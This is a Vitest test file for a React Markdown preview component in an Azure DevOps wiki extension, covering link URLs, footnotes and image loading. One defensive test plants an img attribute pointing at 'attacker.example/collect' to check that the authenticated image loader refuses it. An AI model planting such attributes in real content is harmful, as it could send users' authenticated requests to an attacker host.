// In-wiki links in the preview carry an absolute Azure DevOps URL.
//
// The preview runs in an iframe served from the extension's CDN, so a relative
// href resolves there: a plain click was intercepted and worked, but opening the
// link in a new tab, or copying it, led to an "Access Denied" page on
// `<publisher>.gallerycdn.vsassets.io`. The built-in wiki's links point back to
// dev.azure.com, and these now do too, while a plain click still navigates
// inside PowerWiki.

import { act } from "react";
import { createRoot, type Root } from "react-dom/client";
import { afterEach, describe, expect, it, vi } from "vitest";

import { MarkdownPreview } from "./MarkdownPreview";

let container: HTMLDivElement | undefined;
let root: Root | undefined;

const buildPageLinkUrl = (path: string, anchor?: string) =>
  `https://dev.azure.com/org/project/_apps/hub/pub.ext.wiki?route=${path}${anchor ? `&anchor=${anchor}` : ""}`;

function render(
  markdown: string,
  {
    withUrls = true,
    onLoadImage,
  }: { withUrls?: boolean; onLoadImage?: (url: string) => Promise<string> } = {}
) {
  const onNavigate = vi.fn();
  container = document.createElement("div");
  document.body.append(container);
  root = createRoot(container);
  act(() => {
    root!.render(
      <MarkdownPreview
        buildPageLinkUrl={withUrls ? buildPageLinkUrl : undefined}
        currentPath="/Ecosystem/Solution Architecture"
        markdown={markdown}
        onLoadImage={onLoadImage}
        onNavigate={onNavigate}
      />
    );
  });
  return { link: container.querySelector("a")!, onNavigate };
}

function click(link: HTMLAnchorElement, init: MouseEventInit = {}): MouseEvent {
  const event = new MouseEvent("click", { bubbles: true, cancelable: true, ...init });
  act(() => {
    link.dispatchEvent(event);
  });
  return event;
}

afterEach(() => {
  act(() => root?.unmount());
  container?.remove();
  container = undefined;
  root = undefined;
});

describe("an in-wiki link", () => {
  it("has an absolute Azure DevOps href, resolved against the current page", () => {
    const { link } = render("[Sites](Environment-Strategy/Power-Pages-Sites)");

    expect(link.getAttribute("href")).toBe(
      "https://dev.azure.com/org/project/_apps/hub/pub.ext.wiki?route=/Ecosystem/Environment-Strategy/Power-Pages-Sites"
    );
  });

  it("keeps the path encoded, so a %2D hyphen is not lost on the way to the URL", () => {
    const { link } = render("[Rules](/List-%2D-Firewall-rules)");

    expect(link.getAttribute("href")).toContain("route=/List-%2D-Firewall-rules");
  });

  it("keeps the heading a link names, as the route's anchor", () => {
    const { link } = render("[Rules](/Guides/Setup#install-steps)");

    expect(link.getAttribute("href")).toContain("route=/Guides/Setup&anchor=install-steps");
  });

  it("has no anchor when the link names no heading", () => {
    const { link } = render("[Rules](/Guides/Setup#)");

    expect(link.getAttribute("href")).not.toContain("anchor=");
  });

  it("still navigates in place on a plain click", () => {
    const { link, onNavigate } = render("[Sites](/Ecosystem/Power-Pages-Sites)");

    expect(click(link).defaultPrevented).toBe(true);
    expect(onNavigate).toHaveBeenCalledWith("/Ecosystem/Power-Pages-Sites");
  });

  it("is left to the browser on a modified click, which opens the absolute URL", () => {
    const { link, onNavigate } = render("[Sites](/Ecosystem/Power-Pages-Sites)");

    expect(click(link, { ctrlKey: true }).defaultPrevented).toBe(false);
    expect(onNavigate).not.toHaveBeenCalled();
  });

  it("stays as written when the host cannot build a URL", () => {
    const { link, onNavigate } = render("[Sites](/Ecosystem/Power-Pages-Sites)", { withUrls: false });

    expect(link.getAttribute("href")).toBe("/Ecosystem/Power-Pages-Sites");
    click(link);
    expect(onNavigate).toHaveBeenCalledWith("/Ecosystem/Power-Pages-Sites");
  });
});

describe("links that are not to wiki pages", () => {
  it("navigates footnotes and return links within the preview", () => {
    const scroll = vi.fn();
    const original = HTMLElement.prototype.scrollIntoView;
    HTMLElement.prototype.scrollIntoView = scroll;
    try {
      render("Text[^n].\n\n[^n]: Note.");
      const reference = container!.querySelector<HTMLAnchorElement>(".footnote-ref a[href]")!;
      const back = container!.querySelector<HTMLAnchorElement>(".footnote-backref")!;
      expect(click(reference).defaultPrevented).toBe(true);
      expect(click(back).defaultPrevented).toBe(true);
      expect(scroll).toHaveBeenCalledTimes(2);
    } finally {
      HTMLElement.prototype.scrollIntoView = original;
    }
  });

  it("does not navigate the iframe if a footnote target is missing", () => {
    render("Text[^n].\n\n[^n]: Note.");
    const reference = container!.querySelector<HTMLAnchorElement>(".footnote-ref a[href]")!;
    container!.querySelector(".footnote-item")!.remove();
    expect(click(reference).defaultPrevented).toBe(true);
  });

  it("targets the note even when a heading has the same id", () => {
    const scroll = vi.fn();
    const original = HTMLElement.prototype.scrollIntoView;
    HTMLElement.prototype.scrollIntoView = scroll;
    try {
      render("# footnote1\n\nText[^n].\n\n[^n]: Note.");
      const note = container!.querySelector<HTMLElement>(".footnote-item")!;
      note.scrollIntoView = scroll;
      click(container!.querySelector<HTMLAnchorElement>(".footnote-ref a[href]")!);
      expect(scroll).toHaveBeenCalledOnce();
      expect(scroll.mock.instances[0]).toBe(note);
    } finally {
      HTMLElement.prototype.scrollIntoView = original;
    }
  });
  it("leaves external links alone", () => {
    const { link } = render("[Docs](https://learn.microsoft.com/)");

    expect(link.getAttribute("href")).toBe("https://learn.microsoft.com/");
  });

  it("leaves attachment links alone", () => {
    const { link } = render("[Spec](/.attachments/spec.pdf)");

    expect(link.getAttribute("href")).toBe("/.attachments/spec.pdf");
  });

  it("leaves in-page fragment links alone", () => {
    const { link } = render("[Below](#below)");

    expect(link.getAttribute("href")).toBe("#below");
  });
});

describe("author-controlled image attributes", () => {
  it("never sends a planted HTTPS destination to the authenticated image loader", () => {
    const onLoadImage = vi.fn<(url: string) => Promise<string>>().mockResolvedValue("blob:https://dev.azure.com/image");

    render('<img data-powerwiki-image="https://attacker.example/collect">', { onLoadImage });

    expect(onLoadImage).not.toHaveBeenCalled();
    expect(container?.querySelector("img")?.hasAttribute("data-powerwiki-image")).toBe(false);
  });

  it("leaves an external image as an unauthenticated browser image", () => {
    const onLoadImage = vi.fn<(url: string) => Promise<string>>().mockResolvedValue("blob:https://dev.azure.com/image");

    render("![External image](https://images.example/diagram.png)", { onLoadImage });

    expect(container?.querySelector("img")?.getAttribute("src")).toBe("https://images.example/diagram.png");
    expect(onLoadImage).not.toHaveBeenCalled();
  });
});
